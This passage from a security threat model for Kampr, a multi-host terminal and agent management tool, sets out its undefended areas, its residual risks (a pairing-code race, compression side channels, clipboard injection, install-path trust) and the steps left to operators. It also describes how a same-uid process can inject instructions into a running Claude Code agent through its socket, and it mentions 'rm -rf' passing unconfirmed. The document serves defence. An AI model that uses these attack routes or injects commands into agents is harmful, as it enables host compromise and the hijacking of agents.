can do nothing else with it: it is not a token, opens no socket and names no other path.

**Audit log**, JSONL at 0600, rotating at 8 MiB into one previous generation. It records pairing
creation, arming, rejection, rate-limiting and redemption; authentication rejection and rate-limiting;
passkey registration and authentication; device revocation, role change and renewal; session open,
close, revoke and role change; and `watch`, `unwatch`, `input`, `answer` and `manage` — with `manage`
recording the op, cwd, env, args and every other non-null field. JSONL injection through a device name
or a pane label is genuinely impossible, because every field is serialised rather than formatted.

It deliberately does **not** record typed text — `input` stores a byte count, and the `keys` form a
key count — nor pane output, scrollback or transcript content. `manage` records `env` verbatim, so any secret passed as a pane
environment lands in the log; that is a considered trade in favour of knowing what ran, and it is
worth knowing before you pass one.

**Process spawning is bounded.** A `watch` from any role can cause an `observe` child to spawn, but
the registry keys them by pane, so N watchers of one pane share one child and the bound is "one per
live pane" rather than one per client. `caps` shells out to `herdr session list --json` behind a
10-second node-wide cache, with a spawn counter that exists purely so a test can assert *did not
spawn* rather than *returned quickly*. `session.create` — the only spawn that outlives the node — is
full-role only, and its name is validated to `[A-Za-z0-9_-]{1,64}` because it becomes a directory
name and reaches a command line.

---

## 6. Explicitly not defended

Stated plainly so nobody builds a control that pretends otherwise.

**Full command passthrough is the product.** There is no allow-list, no forbidden-command filter, no
sandbox between a device and a shell. An allow-list would defeat the purpose and would be trivially
bypassed by the shell it is protecting.

**A full-role device is equivalent to a shell.** Not "can run some commands" — a shell, with your
environment, on every host in the herd. Every control in this document exists to decide *who becomes
a device*, and none of them constrain a device afterwards.

**Kampr does not defend the herd from its own agents.** An agent you started has whatever access you
gave it.

**Nor from anything else running as your uid, and the harnesses widen what that is worth.** A live
Claude Code session listens on `/run/user/<uid>/cc-socks/<pid>.sock` and accepts
`{"type":"user", …}` from any process that can open it, with **no authentication on Linux** — the
directory's 0700 mode is the whole control (#348). So a same-uid process does not merely read
files: it can put words in a running agent's mouth and have them acted on. That socket is the
harness's, not Kampr's, and it exists whether or not a node is installed — but it belongs here,
because "another process as you" is a meaningfully larger adversary on a machine running agents
than on one that is not. It is also why [§3.5](#35-another-uid-on-the-same-host) is the boundary
worth holding: *another* uid is defended, the same uid is not, and the gap between them is wider
than it used to be.

**Kampr does not manage a front door.** It supplies its own TLS or trusts a proxy. It does not
publish, supervise or tear down a tunnel, and it never will — that is a CLI contract it could not
test.

**Kampr does not protect against you.** `manage` can close panes, kill workspaces, start agents and
— since [ADR 0012](adr/0012-one-deliberate-resize-behind-a-panel.md) — reshape a pane's PTY. A
structural action states what it will do before doing it; it does not ask twice.

**A resize reaches someone else's screen, and holding one keeps it there.** `pane.size` is the only
op that claims a PTY. A full-role device may reshape any pane on any node in the herd, and while a
hold is held the person at that desk is ignored (#18) and renders wrong without being told (#298).
It is refused to a read-only device by the same gate as every other `manage` op, it will not go
below 80x24, it releases on its own deadline, and the Zoom row of the held pane's actions says so while a hold is live —
but nothing stops a full-role device doing it, because a full-role device is equivalent to a shell.

**The destructive-command confirmation is off by default.** It exists (`SubmitGuard.kt`) as a
mistap guard on shell panes: one switch per device in Settings, which a pane's zoom sheet can
override either way, and with neither set `rm -rf` goes straight through. It was never a control: anyone who can
type into a pane can already run anything in it. Do not plan around it.

---

## 7. Residual risks, known and real

Each of these is understood, unfixed, and listed here rather than in a backlog.

### 7.1 The pairing-arming race

**The setup.** A pairing code is printed into a Herdr popup pane, and a read-only device watches
panes by design — so a code on a screen is a code an untrusted device has already read. The fix is
that a code minted at the console is **inert until an operator arms it from that console**: the
keypress is the out-of-band channel a watching device does not have. Arming opens a **60-second**
window.

**The residue.** That window is keyed on the code alone. Nothing binds redemption to the device the
operator intended — no nonce, no pre-registration, no peer pinning. **Whoever presents the code first
inside the window wins**, and the claim is atomic, so the loser simply loses.

**What bounds it.** The attacker cannot observe the arming event, so it must poll — and every poll
with the correct code before arming falls into the miss branch and charges an attempt against *every*
outstanding pairing. After ten, the code is dead and the operator is told to make another. The attack
converts itself into a visible denial of service. The per-peer limiter adds friction and is defeated
by rotating source addresses; the global counter is not.

**Why it is still real.** The CLI tells the operator to type the code on the device *first* and then
press Enter, so the window opens at a moment an attacker can predict — immediately before a
legitimate redemption. One well-timed poll suffices, and the reward is a **full-role** device. The
mitigation is the attempt counter, not exclusivity.

**Operator guidance:** watch the window. If arming reports *"that code is no longer valid"*, treat it
as an attempted theft rather than as a typo, and audit your device list.

**Also worth knowing:** the "nothing can be watching yet" shortcut that auto-arms the first code
checks only for active *Kampr* devices. A local user, or anyone already attached to the Herdr
session, can read that pane regardless.

### 7.2 A mid-session demotion is announced — decided and closed

Demoting a device from `full` to `readonly` takes effect within two seconds, is audited, and **is
now sent to the client** on the socket it is already holding, as
[`role`](./04-wire-protocol.md#role--this-devices-role-changed-mid-connection). A promotion travels
the same way, so a device upgraded to full gains its affordances without reconnecting.

The decision the previous revision of this section asked for was made this way: a **new message**,
not a re-sent `hello`. `hello` is defined as the first message on a connection, and quietly making
it re-sendable would have broken that contract for every future reader; a dedicated `t` is additive,
and the node ignores unknown `t` values in both directions, so an older client carries on exactly
as before. Tests: `live.rs::a_demotion_and_a_promotion_are_both_announced_on_the_open_socket`
asserts the frames on a real socket *and* that no second `hello` precedes them, and the client's
`RoleChangeTest` drives the same bytes through a real WebSocket into the real store and asserts the
write affordances leave and come back without a reconnect.

What is left is inherent rather than a gap: the frame is a courtesy to the UI, never the control.
Enforcement is at the verb and the node re-reads the device row before every write, so a client
that ignores `role` is refused all the same. Revocation and expiry are still different: both send
`error{revoked}` and close.

### 7.3 Pane output is attacker-influenceable

Covered in [§3.3](#33-a-malicious-agent-or-attacker-controlled-content-in-a-pane). Recorded here
because it is a standing property of the system rather than a bug to be closed: the terminal surface
is the most attacker-influenced thing in the product, and every change to it inherits that. The
CSP hash, the canvas rendering, the strict scheme match and the refusal to auto-navigate are all one
control, and weakening any of them weakens the set.

**A pane can write to a clipboard, and that is on purpose** ([`docs/34`](./34-clipboard.md)). Anything that
prints in a pane you are looking at can put text on that device's clipboard, as it can in any
terminal that honours `OSC 52`. So a pasted command may not be the one you copied. What bounds it:
the pane has to be one you are watching on the device last used there, the device says which machine
copied, reads are never answered, and it can be turned off per device.

### 7.4 The bottom rung is cleartext, and the banner is the only thing saying so

A token on a plain-HTTP LAN is replayable by anyone on the path. The persistent banner is not
decoration and must not become dismissible. The 30-day expiry exists to force a deliberate decision
to keep operating that way.

### 7.5 `renew` extends a token in place

`POST /api/devices/{id}/renew` extends the device row and every one of that device's **live** token
rows to the same new expiry, in one transaction. In place, not a re-mint: nothing can hand a new
token to a phone the node is currently refusing, so a renew that minted would still be a re-pair.
The device that pressed Renew keeps the token it is already holding.

Three properties hold it in the fail-safe direction:

- **Revoked stays revoked.** The token update is `WHERE revoked_at IS NULL`, and a revoked *device*
  is not un-revoked by a renewal either — `revoked_at` is untouched, and `Device::active` still
  refuses it.
- **No expiry is invented.** The new expiry is `Auth::expiry`, the same value pairing mints with, so
  a renewal grants exactly the term a fresh pairing would, and never more.
- **One transaction.** A device row extended with its token left behind is the failure this
  replaced, and it is not reachable a row at a time.

Renewal remains manual and audited (`device.renewed`, carrying the new expiry and how many token
rows it covered). On Tier 0 there is deliberately no renew-on-activity: the 30-day term exists to
force a decision to keep operating in cleartext, and a term that slides whenever the device connects
is not a term. A passkey tier's term does slide (§5), because there it is bounding a token nobody
uses, not asking a question about cleartext.

### 7.6 An unparseable role in the database reads as read-only

The `devices.role` column is `TEXT NOT NULL` with no `CHECK` constraint, so corruption or a future
migration could write a string nothing parses. It fails **closed**: `Role` derives
`#[default] Readonly` and `device_from_row` uses `.parse().unwrap_or_default()`, so an unreadable
role is the least privilege rather than the most. The missing `CHECK` constraint is still worth
adding — a column that can hold nonsense is a column that will — but the failure direction is right.

### 7.7 The unauthenticated surface does real work

Two endpoints do memory-hard work for a caller who has proved nothing, and both run one argon2id
pass at 19 MiB per attempt:

- `POST /auth/pair`, where the per-peer limiter runs *before* the digest.
- `GET /mesh`, where an anonymous caller signs the handshake with its own freshly generated key and
  presents any string as a join code. It is guarded by three things: `mesh.accept` is **off by
  default**, so a node that never meshes does not answer at all; a per-peer limiter runs before the
  join code is consulted, as `/auth/pair`'s does before its digest, and a miss is audited as
  `mesh.rate_limited` — it is charged only for a key not enrolled here, so a stranger sharing an
  address with an enrolled node (behind a proxy or the ssh tunnel) cannot lock it out; and a
  semaphore caps handshakes in flight, which is what bounds the memory when an attacker rotates
  source addresses past the limiter. A handshake that stalls is hung up after fifteen seconds so it
  cannot hold a permit indefinitely. Without the limiter a stranger could also burn every
  outstanding join code, because a miss charges each one an attempt and ten kills them.

  **The residual is availability, deliberately.** Someone rotating addresses can hold every
  handshake permit and keep a genuine peer from joining for as long as they keep it up. That is the
  trade the cap buys: an attacker who can delay a join, instead of one who can exhaust the host's
  memory and take the herd down with it. It costs nothing while `mesh.accept` is off.

The SQLite pool is four connections, which is the next bound behind both. `POST
/auth/webauthn/authenticate/start` is unauthenticated, un-origin-checked, and parks ceremony state
behind a 128-entry cap. None is a large lever; all are levers.

**A hub's memory is bounded by what a peer sends, not by what it claims.** A relayed pane's shadow
allocates from the geometry in a `grid.reset`, so a ~100 byte frame claiming `65535x65535` asked for
159 GiB until the grid was clamped; and its style and hyperlink tables are appended to across
messages and never evicted from, so a peer sending small, well-formed messages often enough grew
either without limit. The same was true of a relayed pane's scrollback, whose rows the hub kept
however many a peer sent, each as wide as the peer claimed, and of `herd.patch`, which added nodes
and panes without limit. All of them are ceilings on the hub side now: the scrollback holds one ring
of the same depth the peer keeps, dropping from the top and saying so with `capped`, at most a
grid's width; and a link whose herd outgrows its cap on nodes or panes is closed. Each is generous
against every pane ever measured here and unreachable by anything speaking the protocol honestly.

Live sockets and inbound message size are bounded too: `limits.sockets` client sessions at once,
`limits.mesh_handshakes` handshakes, and about 11 MiB per message on `/ws` (the largest paste,
base64'd, or up to four of them being put together from chunks) and 16 MiB on `/mesh` — against tungstenite's 64 MiB/16 MiB defaults when it served them.
The two differ because a mesh link is the client protocol backwards, so a hub *reads* a peer's
server frames, and a scrollback document runs to several megabytes on a pane deep enough to fill
the ring. **Both ceilings are on what a message inflates to**, not its bytes on the wire: both
sockets speak permessage-deflate, and 32 MiB of one character arrives as 32 KB.

A cap on sessions is only a bound if sessions are also *released*, and one class of client never
released: a peer that freezes rather than closing — a phone suspended in the background, a laptop
asleep, a NAT that dropped the flow — leaves a socket whose kernel is alive and answering TCP's
window probes with a zero window, which resets the probe counter, so nothing below ever errors and
the session was served indefinitely (#284, measured still held after twenty-five minutes). It cost
a permit out of `limits.sockets` and, while it held a watch on a producing pane, as much of herdr
as a live viewer. `limits.client_keepalive_secs` is the answer: the node pings each client socket
on that interval and drops one that leaves three unanswered, and bounds the send itself by the same
deadline for the case where the write is what hangs. Unauthenticated exhaustion of `limits.sockets`
was never the risk — a socket needs a token — but a fleet of phones that come and go is the
ordinary case, not an attack.

**Connection-rate and per-IP limiting are still the reverse proxy's job.** A publicly exposed node
is expected to sit behind nginx with `limit_conn` and `limit_req`; nothing in Kampr replaces those,
and the bounds above are a floor for the case where the proxy is misconfigured, not a substitute
for one.

### 7.8 The install path grants RCE by construction

Both installers fetch a binary that will run as you and hold your herd. They verify a `SHA256SUMS`
manifest and a keyless signature over it, pinned to the release workflow's identity — with
`KAMPR_ALLOW_UNVERIFIED=1` as an explicit escape hatch for a local build. A missing bundle and a
signature that does not verify are fatal on any base but one the operator pointed the installer at
themselves: the checksums travel with the tarball, so they establish who served it and never who
built it. A host with no `cosign` to check the signature with is **not** fatal by default: the
install proceeds and says the signature went unchecked, because a host that has never heard of
sigstore is the common case and was indistinguishable from the attack. `KAMPR_REQUIRE_SIGNATURE=1`
makes it fatal again, and is what to set when installing on a host outside your own network. **It has never run against a real published release**, because
no tag has been pushed, so the workflow itself — cross-compilation, signing, publication — is
unexercised. Treat the first release as unproven and check the signature by hand.

Separately, the `herdr` binary is resolved rather than named: `[herdr] binary`, then
`HERDR_BIN_PATH`, then `PATH`, then the directory kampr's own executable sits in, then the usual
install prefixes (`kampr-herdr/src/locate.rs`). That is operator-controlled and never
wire-controlled, but a poisoned `PATH` — or a writable directory beside the kampr binary — in the
service environment is a full compromise. `kampr init` and `kampr service install` record the
absolute path they resolved in `config.toml`, and a configured path with a separator in it is used
verbatim and never searched for, so a pinned node does not consult the environment at all.

### 7.9 A notification puts the agent's question on a locked screen

Kampr deliberately puts the blocked agent's actual question in the notification body, because
identifying *which* agent needs you and making you open the app to find out *what* it wants is the
known gap in the prior art. The consequence is that the question is displayed **outside every
authentication boundary in this document** — on a lock screen, in a notification shade, mirrored to
whatever else the phone syncs notifications to, and passed through a third-party push service.

Web Push payloads are end-to-end encrypted to the subscription's own keys, so the push service does
not read them; the phone's own notification handling is the exposure. An agent question routinely
quotes a command, a path or a file being edited. The desktop app's notifications are drawn by the
desktop's own server and are as visible as anything else on that screen.

There is no per-agent mute and no "identify only" mode. If any pane in the herd handles something
that must not appear on a lock screen, do not enable push for that device.

### 7.10 A herd can be silently stale

Probe #70: a herdr server was killed under a live watcher and nothing told the client — the node
reconnected on its own and re-emitted a reset, but `online` stayed `true` for the whole outage. This
is now surfaced as `herdr_unavailable`, and it is recorded here because *an interface that shows a
frozen terminal as a live one is a security-relevant lie*: it invites someone to believe a command
took effect. The same failure multiplies across a mesh link, which is why per-node health is part of
the design rather than a nicety.

### 7.11 Compression puts pane content and attacker content in one deflate context

Every socket that offers permessage-deflate gets it, with one context for the life of the
connection, because that context is the whole saving (a busy pane's patches: 183 KB as text, 7 KB
through it). That is the shape CRIME and BREACH exploit: when a secret and attacker-chosen text are
compressed together, the compressed length says how much of the attacker's guess matched.

Here the secret would be another pane's content and the guess would be text the attacker gets into
a pane the same client is watching. It needs all of: content in a watched pane, a view of the
ciphertext's lengths, and many rounds with the victim watching both panes while the guesses go by.
No credential rides in a compressed frame — the token is in the upgrade's headers, which are not —
and an attacker who can already type into a watched pane (§3.3) has easier ways to read the
terminal next to it. Accepted, and recorded because it is a property of the transport rather than
of any one message.

---

## 8. What an operator must do

Kampr cannot do these for you.

1. **Stay on loopback until you have read this document.** `--bind` is the moment the threat model
   changes. Nothing binds off-loopback without being asked to.
2. **Get to the middle rung.** A hostname and a real certificate is the single highest-value change
   available: it turns on passkeys, ends cleartext, and costs a DNS-01 wildcard on a name that never
   leaves your LAN. Every other rung is optional.
3. **Set the canonical origin *before* enrolling a passkey.** A passkey is bound to an origin and
   does not survive a change of one. The credential rows survive and become inert; there is no
   migration path and no warning at startup. What each surface needs before a passkey is possible at
   all — and why the Android app needs a hostname Google's servers can fetch a file from, which is a
   constraint no local configuration substitutes for — is [`10-passkeys.md`](./10-passkeys.md).
4. **Decide `trust_proxy` deliberately.** List only the addresses your proxy connects from — with
   Caddy in Docker on another machine, that machine's LAN address. Anything listed can forge every
   rate limit's key.
5. **Put the gate in front of anything the internet can reach**, or use a VPN instead.
   [docs/15 §8](./15-mesh-deployment.md#8-exposing-to-the-internet).
6. **Keep the device list short, and use `readonly` for what it is.** Read-only bounds damage, not
   disclosure: such a device reads every terminal on the host. It is for a device you half-trust, not
   one you do not trust.
7. **Watch the arming window.** [§7.1](#71-the-pairing-arming-race). A failed arming is a signal.
8. **Read the audit log occasionally.** It is at `<state-dir>/audit.jsonl`, it rotates once, and it
   is the only forensic record. If it matters, ship it somewhere append-only.
9. **Do not rely on the uid boundary once Kampr is installed**, unless you have given the port its
   own network namespace or a uid owner-match rule. [§2](#2-trust-boundaries).
10. **Compare a mesh fingerprint out of band** if the join crosses a network you do not control, and
   **join over `wss://`** — `--fingerprint` protects this node's signature, not the join code, which
   is already on the wire when the pin is checked. Joining a hub hands it your terminals.
   [§3.6](#36-a-compromised-hub-or-a-node-impersonating-a-peer).
11. **Lock your phone.** [§3.2](#32-someone-holding-your-unlocked-phone) is not defended and Kampr has
   no plans to defend it.
12. **Verify the binary.** [§7.8](#78-the-install-path-grants-rce-by-construction).

---

## 9. Maintaining this document

- A control that is weaker than it reads belongs in [§5](#5-controls-and-what-each-one-actually-buys)
  with the weakness stated inline, not in a footnote.
- A risk that is understood and unfixed belongs in [§7](#7-residual-risks-known-and-real). It leaves
  when the fix has a test proving it, and not before — the same rule
  [`06-audit.md`](./06-audit.md) uses.
- **A control listed here that the code does not implement is worse than no control**, because it
  invites someone to skip a real one that would have covered them. Every claim above was checked
  against the code on 2026-08-20; re-check before trusting one.
- Nine of the defects an audit found in this area were real, and their root cause was that tests were
  written from the same mental model as the code. The security tests that replaced them drive the
  socket that is already open, which is precisely what the old ones avoided doing. Keep that habit.
